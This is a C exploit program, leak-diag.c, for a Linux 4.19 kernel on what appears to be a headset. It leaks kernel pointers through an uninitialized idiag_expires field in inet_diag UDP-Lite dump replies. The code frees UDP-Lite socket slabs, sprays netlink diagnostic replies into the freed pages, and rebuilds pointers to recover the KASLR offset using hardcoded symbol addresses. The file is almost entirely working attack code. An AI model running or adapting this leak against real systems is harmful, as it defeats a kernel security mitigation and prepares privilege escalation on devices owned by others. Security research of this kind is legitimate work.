/*
 * leak-diag.c - cross-cache kernel pointer leak through inet_diag.
 *
 * The UDP/UDP-Lite dump path calls udp_diag_get_info(), which writes only
 * idiag_rqueue and idiag_wqueue.  It does not write idiag_expires.  The
 * reply skb is allocated with kmalloc-4096 (order-3 slab, 8 objects) and
 * the uninitialized field is returned to user space.
 *
 * This program frees full UDP-Lite socket slab blocks (order-3, 28 objects
 * of 1152 bytes), then sprays NETLINK_SOCK_DIAG dump replies into the
 * leftover kmalloc-4096 pages.  Each reply message has size 116 bytes when
 * INET_DIAG_MEMINFO is requested, so the uninitialized expires word lands
 * at controlled offsets in every 4096-byte page.  Some of those offsets
 * match low/high halves of the old socket's kernel pointers:
 *
 *   message 13, page 3 -> slot 12 sk_prot low 32 bits
 *   message  2, page 5 -> slot 18 sk_prot high 32 bits
 *   message  3, page 4 -> slot 14 sk_data_ready low 32 bits
 *   message  1, page 5 -> slot 19 sk_net high 32 bits
 *   message 23, page 3 -> slot 13 sk_net low 32 bits
 *
 * It prints the raw candidate values and reconstructs the KASLR offset
 * when both halves match a known symbol.  The program does not trigger
 * CVE-2026-98276 and does not free a live socket twice.  Run only on the
 * target headset (the offsets are for its 4.19 kernel), not on the host.
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <linux/inet_diag.h>
#include <linux/netlink.h>
#include <linux/sock_diag.h>
#include <netinet/in.h>
#include <sched.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <time.h>
#include <unistd.h>

#ifndef IPPROTO_UDPLITE
#define IPPROTO_UDPLITE 136
#endif
#ifndef NETLINK_SOCK_DIAG
#define NETLINK_SOCK_DIAG 4
#endif
#ifndef SOCK_DIAG_BY_FAMILY
#define SOCK_DIAG_BY_FAMILY 20
#endif
#ifndef INET_DIAG_MEMINFO
#define INET_DIAG_MEMINFO 1
#endif

/* Target build 52371960030000150, kernel 4.19.325-cip132-st16 */
#define LINK_UDPLITE_PROT       0xffffff8009d17928ULL
#define LINK_INIT_NET           0xffffff8009d0e180ULL
#define LINK_SOCK_DEF_READABLE  0xffffff8008d42550ULL
#define LINK_UDP_DESTRUCT_SOCK  0xffffff8008e354f8ULL
#define KASLR_BIT36             0x1000000000ULL
#define KASLR_MAX               0x2fffe00000ULL
#define KASLR_ALIGN             0x200000ULL
#define KASLR_LOW_MASK          0x1fffffULL

#define NGEN        64
#define NPRE        128
#define NPOST       256
#define NTARGET_MAX 561
#define NL_DUMP_SZ  3776
#define MAX_SAMPLES 32768
#define MAX_HIGHS   1024
#define MAX_LOWS    64

struct sample {
	uint32_t w;
	uint32_t v;
};

static struct sample samples[MAX_SAMPLES];
static int nsamples;

static uint32_t highs[MAX_HIGHS];
static int nhighs;

static struct {
	uint32_t v;
	uint64_t link;
	const char *name;
	int count;
	uint32_t first_w;
} lows[] = {
	{ 0, LINK_UDPLITE_PROT,       "udplite_prot",       0, 0 },
	{ 0, LINK_INIT_NET,           "init_net",           0, 0 },
	{ 0, LINK_SOCK_DEF_READABLE,  "sock_def_readable",  0, 0 },
	{ 0, LINK_UDP_DESTRUCT_SOCK,  "udp_destruct_sock",  0, 0 },
};
#define NLOWS ((int)(sizeof(lows) / sizeof(lows[0])))

static inline uint64_t now_ns(void)
{
	struct timespec ts;

	clock_gettime(CLOCK_MONOTONIC, &ts);
	return (uint64_t)ts.tv_sec * 1000000000ull + (uint64_t)ts.tv_nsec;
}

static int pin_cpu(int cpu)
{
	cpu_set_t set;

	CPU_ZERO(&set);
	CPU_SET(cpu, &set);
	return sched_setaffinity(0, sizeof(set), &set);
}

static int make_udplite_bound(void)
{
	struct sockaddr_in sa;
	int fd = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDPLITE);

	if (fd < 0)
		return -1;
	memset(&sa, 0, sizeof(sa));
	sa.sin_family = AF_INET;
	sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	sa.sin_port = 0;
	if (bind(fd, (struct sockaddr *)&sa, sizeof(sa)) != 0) {
		close(fd);
		return -1;
	}
	return fd;
}

static int open_diag_socket(void)
{
	struct sockaddr_nl snl;
	int fd = socket(AF_NETLINK, SOCK_RAW, NETLINK_SOCK_DIAG);

	if (fd < 0)
		return -1;
	memset(&snl, 0, sizeof(snl));
	snl.nl_family = AF_NETLINK;
	if (bind(fd, (struct sockaddr *)&snl, sizeof(snl)) != 0) {
		close(fd);
		return -1;
	}
	return fd;
}

static int send_diag_dump(int fd)
{
	unsigned char sbuf[128];
	struct nlmsghdr *nlh = (struct nlmsghdr *)sbuf;
	struct inet_diag_req_v2 *req;
	struct sockaddr_nl snl;
	ssize_t n;

	memset(sbuf, 0, sizeof(sbuf));
	nlh->nlmsg_len = NLMSG_LENGTH(sizeof(struct inet_diag_req_v2));
	nlh->nlmsg_type = SOCK_DIAG_BY_FAMILY;
	nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_DUMP;
	nlh->nlmsg_seq = 0x5151;
	nlh->nlmsg_pid = 0;
	req = (struct inet_diag_req_v2 *)NLMSG_DATA(nlh);
	req->sdiag_family = AF_INET;
	req->sdiag_protocol = IPPROTO_UDPLITE;
	req->idiag_ext = (uint8_t)(1u << (INET_DIAG_MEMINFO - 1));
	req->idiag_states = 0xffffffffu;
	req->id.idiag_sport = 0;
	req->id.idiag_dport = 0;
	req->id.idiag_cookie[0] = 0xffffffffu;
	req->id.idiag_cookie[1] = 0xffffffffu;

	memset(&snl, 0, sizeof(snl));
	snl.nl_family = AF_NETLINK;
	errno = 0;
	n = sendto(fd, sbuf, nlh->nlmsg_len, 0,
		   (struct sockaddr *)&snl, sizeof(snl));
	if (n < 0)
		return -errno;
	if (n != (ssize_t)nlh->nlmsg_len)
		return -EIO;
	return 0;
}

static void add_high(uint32_t v)
{
	int i;

	if (v < 0xffffff80u)
		return;
	for (i = 0; i < nhighs; i++)
		if (highs[i] == v)
			return;
	if (nhighs < MAX_HIGHS)
		highs[nhighs++] = v;
}

static void analyze_value(uint32_t v, uint32_t w)
{
	int j;

	for (j = 0; j < NLOWS; j++) {
		if ((v & KASLR_LOW_MASK) ==
		    ((uint32_t)lows[j].link & KASLR_LOW_MASK)) {
			lows[j].count++;
			if (!lows[j].first_w)
				lows[j].first_w = w ? w : 0xffffffffu;
		}
	}
	add_high(v);
}

static void record_sample(uint32_t w, uint32_t v)
{
	if (nsamples < MAX_SAMPLES) {
		samples[nsamples].w = w;
		samples[nsamples].v = v;
		nsamples++;
	}
	analyze_value(v, w);
}

/* Parse one received netlink chunk.  All messages in these dump replies
 * have the same size; record the position of each expires field in the
 * 4096-byte reply buffer.
 */
static int parse_chunk(const unsigned char *buf, ssize_t n, int fdno,
		       int chunkno, int verbose)
{
	struct nlmsghdr *h;
	int msgs = 0;
	int msg_start = 0;

	for (h = (struct nlmsghdr *)buf; NLMSG_OK(h, (unsigned int)n);
	     h = NLMSG_NEXT(h, n)) {
		int len = (int)((unsigned char *)h - buf);

		if (h->nlmsg_type == NLMSG_DONE) {
			if (verbose && fdno < 2)
				printf("  fd%d chunk%d DONE len=%u\n",
				       fdno, chunkno, h->nlmsg_len);
			break;
		}
		if (h->nlmsg_type == NLMSG_ERROR) {
			struct nlmsgerr *e =
				(struct nlmsgerr *)NLMSG_DATA(h);
			printf("  fd%d chunk%d NLMSG_ERROR=%d\n",
			       fdno, chunkno, e->error);
			break;
		}
		if (h->nlmsg_type != SOCK_DIAG_BY_FAMILY)
			continue;
		if (h->nlmsg_len <
		    NLMSG_LENGTH(sizeof(struct inet_diag_msg)))
			continue;
		if (verbose && fdno == 0 && chunkno == 0 && msgs < 4)
			printf("  fd0 msg%d start=%d len=%u attr_off=%d\n",
			       msgs, len, h->nlmsg_len,
			       len + NLMSG_HDRLEN +
			       (int)sizeof(struct inet_diag_msg));
		if (len + NLMSG_HDRLEN +
		    (int)sizeof(struct inet_diag_msg) <= (int)n + len &&
		    len >= 0) {
			const struct inet_diag_msg *d =
				(const struct inet_diag_msg *)NLMSG_DATA(h);
			uint32_t w = (uint32_t)len + NLMSG_HDRLEN +
				     (uint32_t)offsetof(struct inet_diag_msg,
							idiag_expires);
			record_sample(w, d->idiag_expires);
		}
		msgs++;
		msg_start += h->nlmsg_len;
	}
	(void)msg_start;
	return msgs;
}

static void print_pointer_matches(void)
{
	int j, h;
	uint64_t best_off = 0;
	int nmatch = 0;

	printf("\n--- reconstructed pointers ---\n");
	for (j = 0; j < NLOWS; j++) {
		uint32_t lo = 0;
		int i, nhits = 0;

		if (!lows[j].count)
			continue;
		for (i = 0; i < nsamples; i++) {
			if ((samples[i].v & KASLR_LOW_MASK) ==
			    ((uint32_t)lows[j].link & KASLR_LOW_MASK)) {
				lo = samples[i].v;
				nhits++;
			}
		}
		printf("%-18s low21 matches=%d count=%d first=%08x\n",
		       lows[j].name, nhits, lows[j].count, lo);
		for (h = 0; h < nhighs; h++) {
			uint64_t full = ((uint64_t)highs[h] << 32) | lo;
			uint64_t off;

			if (full < lows[j].link)
				continue;
			off = full - lows[j].link;
			if (off < KASLR_BIT36 || off > KASLR_MAX)
				continue;
			if (off & (KASLR_ALIGN - 1))
				continue;
			printf("  MATCH %-18s full=%016llx high=%08x off=%llx\n",
			       lows[j].name,
			       (unsigned long long)full, highs[h],
			       (unsigned long long)off);
			nmatch++;
			if (strcmp(lows[j].name, "udplite_prot") == 0)
				best_off = off;
		}
	}
	if (best_off)
		printf("KASLR_OFFSET=%llx\n", (unsigned long long)best_off);
	else
		printf("KASLR_OFFSET=not recovered (need more target pages or retry)\n");
	printf("high32 candidates (%d):", nhighs);
	for (h = 0; h < nhighs && h < 32; h++)
		printf(" %08x", highs[h]);
	if (nhighs > 32)
		printf(" ...");
	printf("\n");
	(void)nmatch;
}

static int create_dumps(int *fds, int n, const char *what)
{
	int i, ok = 0;

	for (i = 0; i < n; i++) {
		int rc;

		fds[i] = open_diag_socket();
		if (fds[i] < 0) {
			printf("%s: diag socket failed at %d: errno=%d (%s)\n",
			       what, i, errno, strerror(errno));
			break;
		}
		rc = send_diag_dump(fds[i]);
		if (rc != 0) {
			printf("%s: dump send failed at %d: errno=%d (%s)\n",
			       what, i, -rc, strerror(-rc));
			close(fds[i]);
			fds[i] = -1;
			break;
		}
		ok++;
	}
	printf("%s: %d/%d dump replies allocated\n", what, ok, n);
	return ok;
}

int main(int argc, char **argv)
{
	int verbose = argc > 1 ? atoi(argv[1]) : 0;
	struct rlimit rl;
	int gen[NGEN], pre[NPRE], post[NPOST], targets[NTARGET_MAX];
	int ngen = 0, npre = 0, npost = 0, ntarget = 0;
	int i, chunks = 0, total_msgs = 0;
	int cpu;
	uint64_t t0, t1;
	unsigned char *rbuf;
	struct iovec iov;
	struct msghdr msg;
	struct sockaddr_nl snl;

	setvbuf(stdout, NULL, _IONBF, 0);
	printf("safe cross-cache inet_diag leak probe (target build 300)\n");
	printf("sizeof inet_diag_msg=%zu expires_off=%zu\n",
	       sizeof(struct inet_diag_msg),
	       offsetof(struct inet_diag_msg, idiag_expires));

	if (getrlimit(RLIMIT_NOFILE, &rl) == 0) {
		printf("RLIMIT_NOFILE soft=%llu hard=%llu\n",
		       (unsigned long long)rl.rlim_cur,
		       (unsigned long long)rl.rlim_max);
		if (rl.rlim_cur < rl.rlim_max) {
			rl.rlim_cur = rl.rlim_max;
			(void)setrlimit(RLIMIT_NOFILE, &rl);
		}
	}

	cpu = sched_getcpu();
	if (cpu < 0)
		cpu = 0;
	if (pin_cpu(cpu) != 0)
		printf("pin_cpu(%d) failed: errno=%d\n", cpu, errno);
	printf("pinned to CPU %d\n", cpu);

	for (i = 0; i < NLOWS; i++) {
		lows[i].v = (uint32_t)lows[i].link;
		printf("symbol %-18s link=%016llx low21=%06x\n",
		       lows[i].name, (unsigned long long)lows[i].link,
		       (unsigned)(lows[i].link & KASLR_LOW_MASK));
	}

	/* 1. Bound UDP-Lite sockets: they make the dump produce 32 messages
	 * per first reply skb (32 * 116 = 3712 bytes).
	 */
	for (i = 0; i < NGEN; i++) {
		int fd = make_udplite_bound();
		if (fd < 0) {
			printf("generator bind failed at %d: errno=%d (%s)\n",
			       i, errno, strerror(errno));
			break;
		}
		gen[ngen++] = fd;
	}
	printf("generator sockets: %d/%d bound UDP-Lite sockets\n", ngen, NGEN);
	(void)gen[0];
	if (ngen < 32) {
		printf("need at least 32 generator sockets; stopping\n");
		return 2;
	}

	/* 2. Drain existing free kmalloc-4096 objects before freeing the
	 * UDP-Lite slabs.  The replies stay queued on these netlink sockets.
	 */
	npre = create_dumps(pre, NPRE, "pre-spray");
	if (npre < 8) {
		printf("pre-spray failed; stopping (is NETLINK_SOCK_DIAG blocked?)\n");
		return 2;
	}

	/* 3. Allocate full UDP-Lite slabs (28 objects per order-3 block) and
	 * close all sockets synchronously.  Unbound sockets have no
	 * SOCK_RCU_FREE, so close() runs __sk_destruct inline.
	 */
	t0 = now_ns();
	for (i = 0; i < NTARGET_MAX; i++) {
		int fd = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDPLITE);
		if (fd < 0) {
			printf("target socket failed at %d: errno=%d (%s)\n",
			       i, errno, strerror(errno));
			break;
		}
		targets[ntarget++] = fd;
	}
	printf("target UDP-Lite sockets allocated: %d (%.1f slabs of 28)\n",
	       ntarget, ntarget / 28.0);
	if (ntarget < 56) {
		printf("too few target sockets; stopping\n");
		return 2;
	}
	for (i = 0; i < ntarget; i++)
		close(targets[i]);
	t1 = now_ns();
	printf("closed %d target sockets in %llu us\n", ntarget,
	       (unsigned long long)((t1 - t0) / 1000));
	/* Keep no allocations between the last close and the post-spray. */

	/* 4. Spray kmalloc-4096 dump replies.  First replies are all data
	 * skbs (each contains 32 diag messages).  Send all requests before
	 * receiving anything, so every freed order-3 block is consumed by
	 * data-bearing reply buffers, not by continuation or DONE skbs.
	 */
	npost = create_dumps(post, NPOST, "post-spray");

	/* 5. Receive and parse all post-spray replies, including continuation
	 * data chunks.  Use exactly 3776 bytes so max_recvmsg_len stays equal
	 * to NLMSG_GOODSIZE and continuation replies also use kmalloc-4096
	 * with zero reserve.
	 */
	rbuf = malloc(NL_DUMP_SZ);
	if (!rbuf) {
		printf("malloc failed\n");
		return 2;
	}
	for (i = 0; i < npost; i++) {
		int fd = post[i];
		int c;

		for (c = 0; c < 5; c++) {
			ssize_t n;
			int msgs;

			memset(&msg, 0, sizeof(msg));
			memset(&snl, 0, sizeof(snl));
			iov.iov_base = rbuf;
			iov.iov_len = NL_DUMP_SZ;
			msg.msg_name = &snl;
			msg.msg_namelen = sizeof(snl);
			msg.msg_iov = &iov;
			msg.msg_iovlen = 1;
			errno = 0;
			n = recvmsg(fd, &msg, 0);
			if (n < 0) {
				if (i < 2)
					printf("fd%d recv chunk%d errno=%d (%s)\n",
					       i, c, errno, strerror(errno));
				break;
			}
			if (n == 0)
				break;
			chunks++;
			msgs = parse_chunk(rbuf, n, i, c, verbose);
			total_msgs += msgs;
			if (msg.msg_flags & MSG_TRUNC)
				printf("fd%d chunk%d truncated n=%zd\n",
				       i, c, n);
			if (verbose && i < 2)
				printf("fd%d chunk%d n=%zd msgs=%d\n",
				       i, c, n, msgs);
			if (c > 0 && msgs == 0)
				break;
		}
	}
	printf("received %d chunks, %d diag messages, %d samples\n",
	       chunks, total_msgs, nsamples);

	if (verbose) {
		int shown = 0;

		printf("first samples by window offset:\n");
		for (i = 0; i < nsamples && shown < 40; i++) {
			if (samples[i].w == 300 || samples[i].w == 68 ||
			    samples[i].w == 416 || samples[i].w == 1576) {
				printf("  w=%u v=%08x\n",
				       samples[i].w, samples[i].v);
				shown++;
			}
		}
	}

	print_pointer_matches();

	/* Do not close pre/post sockets before analysis: closing only frees
	 * memory, so it is safe now.  Process exit cleans the rest.
	 */
	free(rbuf);
	return 0;
}
